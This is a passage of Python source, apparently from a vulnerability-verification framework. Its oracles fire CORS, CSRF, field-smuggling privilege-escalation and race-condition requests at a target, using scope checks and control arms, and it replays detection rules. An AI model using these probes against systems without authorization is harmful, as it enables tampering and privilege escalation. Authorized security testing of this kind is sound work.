        login_template, attack_template = p["login_url"], p["attack_url"]
        if not isinstance(login_template, str) or "{next}" not in login_template:
            raise ValueError("login_url must be a string containing {next}")
        if not isinstance(attack_template, str):
            raise ValueError("attack_url must be a string template")
        placeholders = {"target", "nonce", "marker", "identity"} | ({"value", "field"} if kind == "csrf" else set())
        missing = [name for name in sorted(placeholders) if "{" + name + "}" not in attack_template]
        if missing:
            raise ValueError(f"attack_url missing placeholders: {', '.join(missing)}")
        base = p["base"].rstrip("/")
        target_url = base + p["path"]
        read_url = base + p.get("read_path", p["path"])
        identity_url = base + p.get("identity_path", "/identity-js")
        field = p.get("field", "email")
        if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,63}", field):
            raise ValueError("field must be a simple form field name")
        value_path = p.get("value_path", field)
        if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*(?:\.[A-Za-z_][A-Za-z0-9_]*)*", value_path):
            raise ValueError("value_path must be a dot-separated object field path")
        value_template = p.get("value_template", "attacker-{nonce}@lab.invalid")
        if not isinstance(value_template, str):
            raise ValueError("value_template must be a string")
        nonce, control_nonce = rand_hex(8), rand_hex(8)
        value = value_template.replace("{nonce}", nonce)
        control_value = value_template.replace("{nonce}", control_nonce)

        def attack(nonce_value: str, field_value: str) -> str:
            replacements = {
                "target": urllib.parse.quote(target_url, safe=""), "nonce": nonce_value,
                "identity": urllib.parse.quote(identity_url, safe=""),
                "marker": urllib.parse.quote(marker, safe=""), "value": urllib.parse.quote(field_value, safe=""),
                "field": urllib.parse.quote(field, safe=""),
            }
            url = attack_template
            for name, replacement in replacements.items():
                url = url.replace("{" + name + "}", replacement)
            return url

        attack_url, control_attack_url = attack(nonce, value), attack(control_nonce, control_value)
        login_url = login_template.replace("{next}", urllib.parse.quote(attack_url, safe=""))
        target_origin = _origin(target_url)
        attack_origin, control_origin = _origin(attack_url), _origin(control_attack_url)
        if (
            not target_origin or not attack_origin or not control_origin
            or attack_origin == target_origin or control_origin == target_origin
            or attack_origin != control_origin
        ):
            raise ValueError("attack_url origins must match each other and differ from the target origin")
        for url in (target_url, identity_url, attack_url, control_attack_url):
            ctx.validate_browser(url)
        attack_http = ctx.fetch(attack_url, "GET", follow=True)
        control_attack_http = ctx.fetch(control_attack_url, "GET", follow=True)
        timeout = float(p.get("browser_timeout", 15))
        authenticated = ctx.fetch(read_url, "GET", ident, follow=True)
        anonymous = ctx.fetch(read_url, "GET", follow=True)
        ev = {
            "kind": kind, "nonce": nonce, "control_nonce": control_nonce, "identity_marker": marker,
            "target_url": target_url, "read_url": read_url, "identity_url": identity_url, "attack_url": attack_url,
            "control_attack_url": control_attack_url, "login_url": login_url,
            "attack_http": attack_http, "control_attack_http": control_attack_http,
            "authenticated_http": authenticated, "anonymous_http": anonymous,
            "value": value, "control_value": control_value, "value_path": value_path,
        }
        if kind == "cors":
            ev["dom"], ev["browser_error"], ev["browser_decisions"] = ctx.browser(login_url, timeout=timeout)
            ev["anonymous_dom"], ev["anonymous_error"], ev["anonymous_decisions"] = ctx.browser(
                control_attack_url, timeout=timeout
            )
            return ev
        ev["anonymous_dom"], ev["anonymous_error"], ev["anonymous_decisions"] = ctx.browser(
            control_attack_url, timeout=timeout
        )
        ev["after_control"] = ctx.fetch(read_url, "GET", ident, follow=True)
        ev["dom"], ev["browser_error"], ev["browser_decisions"] = ctx.browser(login_url, timeout=timeout)
        ev["after"] = ctx.fetch(read_url, "GET", ident, follow=True)
        return ev

    def decide(self, ev: dict) -> Verdict:
        return self._decide_cors(ev) if ev["kind"] == "cors" else self._decide_csrf(ev)

    def _decide_cors(self, ev: dict) -> Verdict:
        authenticated, anonymous = ev["authenticated_http"], ev["anonymous_http"]
        if authenticated.get("status", 0) == 0 or anonymous.get("status", 0) == 0:
            return Verdict("unprovable", "C", "identity control transport failed", ev)
        marker = ev["identity_marker"]
        if marker not in authenticated.get("body", ""):
            return Verdict("unprovable", "C", "authenticated HTTP read lacks the sealed identity marker", ev)
        if anonymous.get("status") == 200 and marker in anonymous.get("body", ""):
            return Verdict("unprovable", "B", "identity marker is public; there is no authentication boundary", ev)
        dom, anonymous_dom = ev.get("dom") or "", ev.get("anonymous_dom") or ""
        source = ev["attack_http"].get("body", "")
        control_source = ev["control_attack_http"].get("body", "")
        if ev["attack_http"].get("body_artifact") or ev["control_attack_http"].get("body_artifact"):
            return Verdict("inconclusive", "C", "attack-page source was truncated; static markers cannot be excluded", ev)
        if not _cross_origin_decision(ev["browser_decisions"], ev["target_url"], ev["attack_url"], "GET") or not _cross_origin_decision(
            ev["anonymous_decisions"], ev["target_url"], ev["control_attack_url"], "GET"
        ):
            return Verdict("inconclusive", "C", "recorded requests do not prove the attack and control were cross-origin", ev)
        if anonymous_dom and (
            _browser_identity(anonymous_dom, marker, control_source)
            or _browser_result(anonymous_dom, ev["control_nonce"], control_source)
            or _browser_result_text(anonymous_dom, marker, control_source)
        ):
            return Verdict("unprovable", "B", "anonymous browser reached the private cross-origin result", ev)
        if not dom or not anonymous_dom:
            why = ev.get("browser_error") or ev.get("anonymous_error") or "browser unavailable"
            return Verdict("inconclusive", "B", f"cross-origin browser result is unconfirmed: {why}", ev)
        if not _browser_identity(dom, marker, source):
            return Verdict("inconclusive", "C", "browser session identity was not independently confirmed; login failure and refusal are ambiguous", ev)
        if _browser_result(dom, ev["nonce"], source):
            if not _browser_result_text(dom, marker, source):
                return Verdict("unprovable", "C", "cross-origin result element lacks the sealed identity marker", ev)
            return Verdict("proven", "A", "authenticated cross-origin browser read returned the private marker; anonymous control was refused", ev)
        return Verdict("refuted", "A", "authenticated cross-origin read did not return the private marker; anonymous control was refused", ev)

    def _decide_csrf(self, ev: dict) -> Verdict:
        before = ev["authenticated_http"]
        anonymous = ev["anonymous_http"]
        after_control, after = ev["after_control"], ev["after"]
        if any(response.get("status", 0) == 0 for response in (before, anonymous, after_control, after)):
            return Verdict("unprovable", "C", "state or identity control transport failed", ev)
        marker = ev["identity_marker"]
        if any(marker not in response.get("body", "") for response in (before, after_control, after)):
            return Verdict("unprovable", "C", "authenticated state read lost the sealed identity marker", ev)
        if anonymous.get("status") == 200 and marker in anonymous.get("body", ""):
            return Verdict("unprovable", "B", "state marker is public; there is no authentication boundary", ev)
        path = ev["value_path"]
        before_value = _nonce_of(before, path)
        control_value = _nonce_of(after_control, path)
        after_value = _nonce_of(after, path)
        if any(value is None for value in (before_value, control_value, after_value)):
            return Verdict("unprovable", "C", f"state field {path!r} was not readable in every arm", ev)
        if control_value != before_value:
            return Verdict("unprovable", "B", "anonymous browser changed protected state; there is no identity boundary", ev)
        dom, anonymous_dom = ev.get("dom") or "", ev.get("anonymous_dom") or ""
        source = ev["attack_http"].get("body", "")
        control_source = ev["control_attack_http"].get("body", "")
        if ev["attack_http"].get("body_artifact") or ev["control_attack_http"].get("body_artifact"):
            return Verdict("inconclusive", "C", "attack-page source was truncated; static markers cannot be excluded", ev)
        if not _cross_origin_decision(ev["browser_decisions"], ev["target_url"], ev["attack_url"], "POST") or not _cross_origin_decision(
            ev["anonymous_decisions"], ev["target_url"], ev["control_attack_url"], "POST"
        ):
            return Verdict("inconclusive", "C", "recorded requests do not prove the attack and control were cross-origin", ev)
        if not dom or not anonymous_dom:
            why = ev.get("browser_error") or ev.get("anonymous_error") or "browser unavailable"
            return Verdict("inconclusive", "B", f"cross-origin browser write is unconfirmed: {why}", ev)
        if _browser_identity(anonymous_dom, marker, control_source):
            return Verdict("unprovable", "B", "anonymous browser established the protected identity", ev)
        if not _browser_identity(dom, marker, source):
            return Verdict("inconclusive", "C", "browser session identity was not independently confirmed; login failure and refusal are ambiguous", ev)
        if after_value == before_value:
            return Verdict("refuted", "A", "authenticated cross-origin write did not change state; anonymous control was unchanged", ev)
        expected = ev["value"]
        if after_value != expected or ev["nonce"] not in expected:
            return Verdict("inconclusive", "C", "state changed without a fresh, attributed attack value", ev)
        return Verdict("proven", "A", "authenticated cross-origin browser write changed state to a fresh nonce; anonymous control was unchanged", ev)


def _browser_result(dom: str, nonce: str, source: str | None) -> bool:
    return _runtime_attribute(dom, source, "data-hx-result", nonce)


def _browser_identity(dom: str, marker: str, source: str | None) -> bool:
    return _runtime_attribute(dom, source, "data-hx-identity", marker)


def _result_texts(markup: str) -> list[str]:
    return [
        html.unescape(match.group(1))
        for match in re.finditer(r"<pre\b[^>]*\bid=[\"']result[\"'][^>]*>(.*?)</pre>", markup or "", re.I | re.S)
    ]


def _browser_result_text(dom: str, marker: str, source: str | None) -> bool:
    if not any(marker in text for text in _result_texts(dom)):
        return False
    return source is not None and all(marker not in text for text in _result_texts(source))


# --------------------------------------------------------------------------- defense: detection replay


class DetectionReplay(Oracle):
    name = "detection.replay"
    grade = "A"
    doc = (
        "Re-derive hits from recorded rule/events. Grade A requires complete attack recall, no near-miss "
        "benign hits, and survival of non-vacuous rule-relevant mutations. Route path/file mutations "
        "require explicit identifier opt-in."
    )
    requires = ("rule_file", "attack_file")
    optional = ("benign_file", "min_benign", "identifier_fields")

    def collect(self, ctx: Ctx, p: dict) -> dict:
        rule = _read_rule(p["rule_file"])
        attack = _read_events(p["attack_file"])
        benign = _read_events(p["benign_file"]) if p.get("benign_file") else []
        min_benign = int(p.get("min_benign", 1))
        if min_benign < 1:
            raise ValueError("min_benign must be at least 1")
        raw_identifiers = p.get("identifier_fields")
        if raw_identifiers is not None and not isinstance(raw_identifiers, (list, tuple, set)):
            raise ValueError("identifier_fields must be a list")
        identifiers = set(MUTABLE if raw_identifiers is None else raw_identifiers)
        identifiers = {str(field).lower() for field in identifiers}
        mutations = _mutations(rule, attack, identifiers)
        return {
            "rule": rule,
            "rule_sha": sha256(canon(rule))[:16],
            "attack": attack,
            "attack_sha": sha256(canon(attack))[:16],
            "benign": benign,
            "benign_sha": sha256(canon(benign))[:16],
            "mutations": mutations,
            "mutation_sha": sha256(canon(mutations))[:16],
            "min_benign": min_benign,
        }

    def decide(self, ev: dict) -> Verdict:
        rule = ev["rule"]
        attack, benign = ev["attack"], ev["benign"]
        attack_hits = len(_apply(rule, attack))
        benign_hits = len(_apply(rule, benign))
        mutation_metrics = []
        for record in ev["mutations"]:
            hits = len(_apply(rule, record["events"]))
            mutation_metrics.append({
                "field": record["field"],
                "transform": record["transform"],
                "changed": record["changed"],
                "hits": hits,
                "total": len(record["events"]),
            })
        metrics = {
            "attack_hits": attack_hits,
            "attack_total": len(attack),
            "attack_recall": round(attack_hits / len(attack), 3) if attack else 0.0,
            "benign_hits": benign_hits,
            "benign_total": len(benign),
            "benign_fp_rate": round(benign_hits / len(benign), 3) if benign else 0.0,
            "mutations": mutation_metrics,
        }

        def result(status: str, grade: str, reason: str) -> Verdict:
            return Verdict(status, grade, reason, {**ev, "metrics": metrics})

        if not attack:
            return result("unprovable", "C", "no labelled attack events supplied")
        if benign_hits:
            return result("refuted", "A", f"fires on {benign_hits}/{len(benign)} near-miss benign events: noisy rule")
        if attack_hits < len(attack):
            return result(
                "refuted", "A",
                f"missed {len(attack) - attack_hits} of {len(attack)} labelled attack events "
                f"(recall {metrics['attack_recall']:.1%})",
            )
        failed = [m for m in mutation_metrics if m["hits"] < m["total"]]
        if failed:
            failure = failed[0]
            return result(
                "refuted", "A",
                f"mutation {failure['field']}/{failure['transform']} dropped hits "
                f"{failure['hits']}/{failure['total']}: rule is keyed to literal content",
            )
        if not mutation_metrics:
            return result("inconclusive", "B", "no non-vacuous rule-relevant mutation could be generated")
        if len(benign) < ev["min_benign"]:
            reason = (
                "no benign window was supplied to prove silence" if not benign
                else f"benign window of {len(benign)} is smaller than min_benign={ev['min_benign']}"
            )
            return result("inconclusive", "B", reason)
        return result(
            "proven", "A",
            f"recall {attack_hits}/{len(attack)}, benign FP {benign_hits}/{len(benign)}, "
            f"{len(mutation_metrics)} non-vacuous mutations survived",
        )


# Route-like path/file values are not identifiers by default; callers can opt in explicitly.
MUTABLE = (
    "hostname", "host", "computer", "user", "username", "image", "parentimage",
    "sourceip", "destinationip", "processid", "parentprocessid", "subjectusername", "sid",
)
COMMAND_FIELDS = {"commandline", "parentcommandline", "processcommandline", "cmd", "command"}
TEXT_FIELD_HINTS = ("command", "message", "body", "query", "detail", "cmd", "line")


def _read_rule(path: str) -> dict:
    try:
        with open(path) as f:
            rule = json.load(f)
    except (OSError, json.JSONDecodeError) as e:
        raise ValueError(f"cannot read rule {path}: {e}") from None
    if not isinstance(rule, dict):
        raise ValueError("rule must be a JSON object")
    _compiled_logic(rule)
    return rule


def _read_events(path: str) -> list[dict]:
    rows = []
    try:
        with open(path) as f:
            for line_number, line in enumerate(f, 1):
                if not line.strip():
                    continue
                try:
                    row = json.loads(line)
                except json.JSONDecodeError as e:
                    raise ValueError(f"invalid JSON in {path} line {line_number}: {e}") from None
                if not isinstance(row, dict):
                    raise ValueError(f"event in {path} line {line_number} is not an object")
                if "event" in row and not isinstance(row["event"], dict):
                    raise ValueError(f"event payload in {path} line {line_number} is not an object")
                rows.append(row)
    except OSError as e:
        raise ValueError(f"cannot read events {path}: {e}") from None
    return rows


def _compiled_logic(rule: dict) -> list[tuple[str, re.Pattern]]:
    logic = rule.get("logic")
    if not isinstance(logic, dict) or not logic:
        raise ValueError("rule logic must be a non-empty object")
    compiled = []
    for field, pattern in logic.items():
        try:
            compiled.append((str(field), re.compile(str(pattern), re.I)))
        except re.error as e:
            raise ValueError(f"invalid regex for {field}: {e}") from None
    return compiled


def _apply(rule: dict, events: list[dict]) -> list[dict]:
    compiled = _compiled_logic(rule)
    hits = []
    for event in events:
        target = event.get("event", event)
        if all(pattern.search(str(target.get(field, ""))) for field, pattern in compiled):
            hits.append(event)
    return hits


def _shift_text(value: str) -> str:
    if any(char.isdigit() for char in value):
        return re.sub(r"\d", lambda match: str((int(match.group()) + 1) % 10), value)

    def shift(match: re.Match) -> str:
        char = match.group()
        base = ord("a") if char.islower() else ord("A")
        return chr((ord(char.lower()) - ord("a") + 1) % 26 + base)

    return re.sub(r"[A-Za-z]", shift, value)


def _mutate_identifier(value: str) -> str:
    match = re.search(r"[/\\][^/\\]+$", value)
    if match:
        return value[: match.start() + 1] + _shift_text(value[match.start() + 1 :])
    return _shift_text(value)


def _quote_first_token(value: str) -> str:
    parts = value.split(" ", 1)
    if len(parts) != 2 or parts[0].startswith(("\"", "'")):
        return value
    return f'"{parts[0]}" {parts[1]}'


def _mutations(rule: dict, events: list[dict], identifier_fields: set[str]) -> list[dict]:
    records = []
    for field in rule["logic"]:
        lower = field.lower()
        values = [str(event.get("event", event).get(field, "")) for event in events]
        transforms = []
        if lower in identifier_fields:
            transforms.append(("identifier", _mutate_identifier))
        elif any(hint in lower for hint in TEXT_FIELD_HINTS):
            transforms.append(("context", lambda value: f"note={value};end" if value else value))
            if lower in COMMAND_FIELDS:
                transforms.extend([
                    ("whitespace", lambda value: re.sub(r"\s+", "  ", value.strip()) if value.strip() else value),
                    ("quote", _quote_first_token),
                    ("argument", lambda value: f"{value} /fo csv" if value else value),
                ])
        for transform, mutate in transforms:
            changed = 0
            mutated_events = []
            for event, value in zip(events, values):
                updated = mutate(value)
                changed += updated != value
                out = json.loads(json.dumps(event))
                out.get("event", out)[field] = updated
                mutated_events.append(out)
            if changed:
                records.append({
                    "field": field,
                    "transform": transform,
                    "changed": changed,
                    "events": mutated_events,
                })
    return records


# --------------------------------------------------------------------------- state.delta
#
# The general primitive for bugs nobody wrote a textbook page for: business logic, mass assignment,
# privilege escalation, price/quantity tampering, approval bypass. It does not look at the response
# for a signature - it acts, then re-reads state through a separate endpoint and asks whether the
# attacker's field moved anything. The control arm sends the same write WITHOUT the smuggled field,
# so a change that happens either way is not attributable and cannot be claimed.


class StateDelta(Oracle):
    name = "state.delta"
    grade = "A"
    doc = (
        "Act on the target, then re-read state through a separate endpoint: the attacker's field must "
        "move it and the same write without that field must not. The control arm runs first, so one "
        "arm's mutation cannot mask the other's."
    )
    requires = ("read_url", "act_url", "field")
    optional = ("act_method", "act_body", "control_body", "identity_a", "headers_a", "repeats")

    def finding_key(self, p: dict) -> str:
        key = super().finding_key({"url_template": p.get("act_url") or ""})
        return f"{key}|{p.get('field', '')}" if key else ""

    def _read(self, ctx: Ctx, url: str, ident: dict | None) -> dict:
        res = ctx.fetch(url, "GET", ident, follow=True)
        try:
            data = json.loads(res.get("body") or "{}")
        except json.JSONDecodeError:
            data = {}
        return {"res": res, "data": data}

    def collect(self, ctx: Ctx, p: dict) -> dict:
        ident = ctx.resolve_identity(p, "a") or {}
        method = p.get("act_method", "POST").upper()
        body = p.get("act_body") or {}
        if not isinstance(body, dict):
            raise ValueError("state.delta act_body must be a JSON object")
        if p["field"] in body:
            raise ValueError(
                f"state.delta field {p['field']!r} is already in act_body; smuggle a field the write "
                "does not ask for by omitting it from act_body"
            )
        body = {**body, p["field"]: p.get("value", "hx-admin")}
        control = p.get("control_body")
        if control is None:  # the attribution control: the same write, field removed
            control = {k: v for k, v in body.items() if k != p["field"]}
        out = {"field": p["field"], "body": body, "control": control}
        # The control arm runs FIRST: both arms write to the same object, so if the attack ran first
        # its own mutation would mask the control and every case would look attributable.
        for arm, payload in (("c", control), ("a", body)):
            before = self._read(ctx, p["read_url"], ident)
            act = ctx.fetch(
                p["act_url"], method,
                {**ident, "Content-Type": "application/json"},
                json.dumps(payload), follow=True,
            )
            after = self._read(ctx, p["read_url"], ident)
            out[arm] = {
                "act": act,
                "before": before["data"].get(p["field"]),
                "after": after["data"].get(p["field"]),
                "read_before": before["res"],
                "read_after": after["res"],
            }
        return out

    def decide(self, ev: dict) -> Verdict:
        a, c = ev["a"], ev["c"]
        for arm in (a, c):
            if arm["act"]["status"] == 0 or arm["read_after"]["status"] == 0:
                return Verdict("unprovable", "C", "transport failure; not evidence of anything", ev)
        if a["before"] is None or a["after"] is None:
            return Verdict("unprovable", "C", f"field {ev['field']!r} not readable before and after", ev)
        moved = a["after"] != a["before"]
        control_moved = c["after"] != c["before"]
        if not moved and not control_moved:
            return Verdict("refuted", "A", f"the write did not change {ev['field']!r} in either arm", ev)
        if moved and not control_moved:
            return Verdict(
                "proven", "A",
                f"attacker-supplied {ev['field']!r} changed state {a['before']!r} -> {a['after']!r}; "
                "the same write without that field did not",
                ev,
            )
        return Verdict(
            "inconclusive", "C",
            f"{ev['field']!r} moved in both arms: the change is not attributable to the smuggled field",
            ev,
        )


# --------------------------------------------------------------------------- deterministic race limit


def _object_path(res: dict, path: str):
    if res.get("body_artifact"):
        return None
    value = _body_json(res)
    for part in path.split("."):
        if not isinstance(value, dict) or part not in value:
            return None
        value = value[part]
    return value


class RaceLimit(Oracle):
    name = "race.limit"
    grade = "A"
    doc = "Positive-only race proof: exact double redemption of distinct tokens after joint dispatch, with a sequential control. Negative runs are inconclusive, never refuted."
    requires = ("base", "path", "read_path")
    optional = ("body", "field", "value_path", "tokens_path", "mode", "mode_param", "identity_a", "headers_a")

    def finding_key(self, p: dict) -> str:
        key = super().finding_key(p)
        return key.replace("{race}", "{id}") if key else ""

    def collect(self, ctx: Ctx, p: dict) -> dict:
        mode = p.get("mode", "concurrent")
        if mode not in ("concurrent", "sequential"):
            raise ValueError("race.limit mode must be 'concurrent' or 'sequential'")
        mode_param = p.get("mode_param")
        if mode_param is not None and (
            not isinstance(mode_param, str) or not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,63}", mode_param)
        ):
            raise ValueError("mode_param must be a simple query parameter name")
        if (
            not isinstance(p["path"], str) or not isinstance(p["read_path"], str)
            or "{race}" not in p["path"] or "{race}" not in p["read_path"]
        ):
            raise ValueError("path and read_path must contain {race} for fresh isolated resources")
        body = p.get("body") if p.get("body") is not None else {}
        if not isinstance(body, dict):
            raise ValueError("race.limit body must be an object")
        field = p.get("field", "token")
        value_path = p.get("value_path", "count")
        tokens_path = p.get("tokens_path", "tokens")
        for name, value in (("field", field), ("value_path", value_path), ("tokens_path", tokens_path)):
            if not isinstance(value, str) or not re.fullmatch(
                r"[A-Za-z_][A-Za-z0-9_]*(?:\.[A-Za-z_][A-Za-z0-9_]*)*", value
            ):
                raise ValueError(f"{name} must be a dot-separated field path")
        ident = ctx.resolve_identity(p, "a") or {}
        ua_values = [
            value for key, value in ident.items()
            if isinstance(key, str) and key.lower() == "user-agent"
        ]
        if any(not isinstance(value, str) or not value for value in ua_values) or len(set(ua_values)) > 1:
            raise ValueError("race.limit identity must have one non-empty User-Agent value")
        ua = ua_values[0] if ua_values else ctx.UA
        ident = {
            key: value for key, value in ident.items()
            if not isinstance(key, str) or key.lower() != "user-agent"
        }
        base = p["base"].rstrip("/")
        nonce, control_nonce = rand_hex(8), rand_hex(8)

        def act_url(race: str, arm_mode: str) -> str:
            url = base + p["path"].replace("{race}", race)
            if mode_param:
                url += ("&" if "?" in url else "?") + urllib.parse.urlencode({mode_param: arm_mode})
            return url

        def read_url(race: str) -> str:
            return base + p["read_path"].replace("{race}", race)

        def send(url: str, token: str) -> dict:
            payload = {**body, field: token}
            return ctx.fetch(
                url, "POST",
                {**ident, "User-Agent": ua, "Content-Type": "application/x-www-form-urlencoded"},
                urllib.parse.urlencode(payload), follow=False,
            )

        def arm(race: str, arm_mode: str, tokens: list[str]) -> dict:
            url = act_url(race, arm_mode)
            if arm_mode == "concurrent":
                from .race import run_pair

                specs = []
                for token in tokens:
                    decision = ctx.scope.resolve_url(url, "POST")
                    ctx.evidence.emit(
                        "scope.decision", action={"primitive": "http", "url": url, "concurrent": True},
                        **{"decision": decision.as_event()},
                    )
                    if not decision.allow:
                        raise PermissionError(f"scope denied: {decision.rule} for {decision.target}")
                    specs.append({
                        "url": url, "method": "POST",
                        "headers": {
                            **ident, "User-Agent": ua,
                            "Content-Type": "application/x-www-form-urlencoded",
                        },
                        "body": urllib.parse.urlencode({**body, field: token}), "timeout": ctx.timeout,
                    })
                responses = run_pair(specs, timeout=ctx.timeout + 2)
            else:
                responses = [send(url, token) for token in tokens]
            return {
                "url": url, "read_url": read_url(race), "tokens": tokens,
                "responses": responses,
                "after": ctx.fetch(read_url(race), "GET", {**ident, "User-Agent": ua}, follow=True),
            }

        return {
            "mode": mode, "mode_param": mode_param, "limit": 1, "field": field,
            "value_path": value_path, "tokens_path": tokens_path,
            "attack": arm(rand_hex(8), mode, [f"{nonce}-a", f"{nonce}-b"]),
            "control": arm(rand_hex(8), "sequential", [f"{control_nonce}-a", f"{control_nonce}-b"]),
        }

    def decide(self, ev: dict) -> Verdict:
        attack, control = ev["attack"], ev["control"]
        responses = attack["responses"] + control["responses"]
        if any(response.get("status", 0) == 0 for response in responses) or any(
            arm["after"].get("status", 0) == 0 for arm in (attack, control)
        ):
            return Verdict("unprovable", "C", "race transport failed; no invariant is inferred", ev)
        attack_count = _object_path(attack["after"], ev["value_path"])
        attack_tokens = _object_path(attack["after"], ev["tokens_path"])
        control_count = _object_path(control["after"], ev["value_path"])
        control_tokens = _object_path(control["after"], ev["tokens_path"])
        if (
            not isinstance(attack_count, int) or isinstance(attack_count, bool)
            or not isinstance(control_count, int) or isinstance(control_count, bool)
            or not isinstance(attack_tokens, list) or not isinstance(control_tokens, list)
            or not all(isinstance(token, str) for token in attack_tokens + control_tokens)
        ):
            return Verdict("unprovable", "C", "read-back lacks an integer count and token list in both arms", ev)
        control_ok = (
            [response.get("status") for response in control["responses"]] == [200, 409]
            and control_count == 1 and len(control_tokens) == 1
            and control_tokens[0] == control["tokens"][0]
        )
        if not control_ok:
            return Verdict("inconclusive", "C", "sequential control did not preserve the one-redemption invariant", ev)
        statuses = [response.get("status") for response in attack["responses"]]
        if ev["mode"] == "sequential":
            if attack_count > 1:
                return Verdict("inconclusive", "C", "multiple redemptions occurred without joint dispatch; this is not a race proof", ev)
            return Verdict("inconclusive", "C", "sequential requests exercised no race window; no absence is inferred", ev)
        if (
            statuses == [200, 200] and attack_count == 2 and len(attack_tokens) == 2
            and set(attack_tokens) == set(attack["tokens"])
        ):
            configuration = (
                f"; mode parameter {ev['mode_param']!r} is part of the tested configuration"
                if ev.get("mode_param") else ""
            )
            return Verdict(
                "proven", "A",
                "two requests dispatched together both redeemed one resource; "
                "the sequential control preserved the limit" + configuration,
                ev,
            )
        if (
            sorted(statuses) == [200, 409] and attack_count == 1 and len(attack_tokens) == 1
            and attack_tokens[0] in attack["tokens"]
        ):
            return Verdict(
                "inconclusive", "C",
                "the invariant held in this run; black-box evidence cannot prove absence of a race", ev,
            )
        return Verdict("inconclusive", "C", "concurrent responses and persisted state do not prove a unique race outcome", ev)


REGISTRY: dict[str, Oracle] = {
    o.name: o
    for o in (
        IdorDifferential(),
        SsrfOob(),
        OobInject(),
        XssExecute(),
        BrowserIdentity(),
        HttpDiff(),
        ClassProof(),
        StateDelta(),
        RaceLimit(),
        DetectionReplay(),
    )
}


def get(name: str) -> Oracle:
    if name not in REGISTRY:
        raise KeyError(f"unknown oracle {name!r}; known: {', '.join(sorted(REGISTRY))}")
    return REGISTRY[name]


def catalogue() -> list[dict]:
    return [
        {"name": o.name, "grade": o.grade, "params": list(o.requires), "optional": list(o.optional), "doc": o.doc}
        for o in sorted(REGISTRY.values(), key=lambda x: x.name)
    ]
